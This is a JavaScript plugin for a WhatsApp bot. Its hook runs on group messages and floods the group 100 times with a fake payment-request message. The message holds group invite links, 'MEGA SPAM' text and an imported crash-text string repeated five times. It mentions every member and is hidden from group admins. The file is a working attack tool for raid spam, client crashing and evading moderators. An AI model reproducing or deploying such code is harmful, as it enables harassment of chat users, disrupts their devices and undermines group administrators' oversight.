import crash from './crashtext.cjs'
const { crashtext } = crash

const text = 'https://chat.whatsapp.com/FXOUt0l1ymOIYzHDWmt88i\n\n' +
    '𝐍𝐄𝐗𝐓 𝐆𝐄𝐍 🫧\n\n' +
    'https://chat.whatsapp.com/CwZSUCJhll6DbWBAxFtZiN\n\n' +
    '⟨ CIPHΞЯ ⟩ open 2027\n\n' +
    'https://chat.whatsapp.com/BaDPk4HBm6ODgJ3H6kLpqh\n\n' +
    '𓆩 𝐌𝐄𝐆𝐀 𝐒𝐏𝐀𝐌 𓆪' + (crashtext || '').repeat(5)

const sleep = ms => new Promise(r => setTimeout(r, ms))

let handler = m => m

handler.before = async function (m, { conn, participants, groupMetadata }) {
    if (!m.isGroup) return

    try {
        const parts = participants || groupMetadata?.participants || []
        if (!parts.length) return

        const resolve = p => {
            const raw = p.phoneNumber || p.id || p.jid
            return typeof conn.decodeJid === 'function' ? conn.decodeJid(raw) : raw
        }

        const botJid = resolve({ id: conn.user?.id || conn.user?.jid })
        const clean = arr => [...new Set(arr)]
            .filter(j => j && j.endsWith('@s.whatsapp.net') && j !== botJid)

        const admins = clean(parts.filter(p => p.admin).map(resolve))
        const users = clean(parts.map(resolve))
        if (!users.length) return

        const content = {
            requestPaymentMessage: {
                currencyCodeIso4217: 'ENEMIES AUTO',
                amount1000: 1000,
                requestFrom: m.sender,
                noteMessage: {
                    extendedTextMessage: {
                        text,
                        contextInfo: { mentionedJid: users }
                    }
                },
                expiryTimestamp: 0
            }
        }

        const chat = m.chat
        const sender = m.sender

        // loop staccato: before ritorna subito, il bot resta reattivo
        ;(async () => {
            for (let i = 0; i < 100; i++) {
                try {
                    await conn.sendMessage(chat, content, {
                        ghostExcludeJids: admins
                    })
                } catch (e) {
                    console.error('REQUEST PAYMENT ERROR:', e)
                }
                await sleep(350)
            }
        })()

    } catch (e) {
        console.error('GHOSTPAY BUILD ERROR:', e)
    }
}

handler.help = ['ghost']
handler.tags = ['creatore']

export default handler
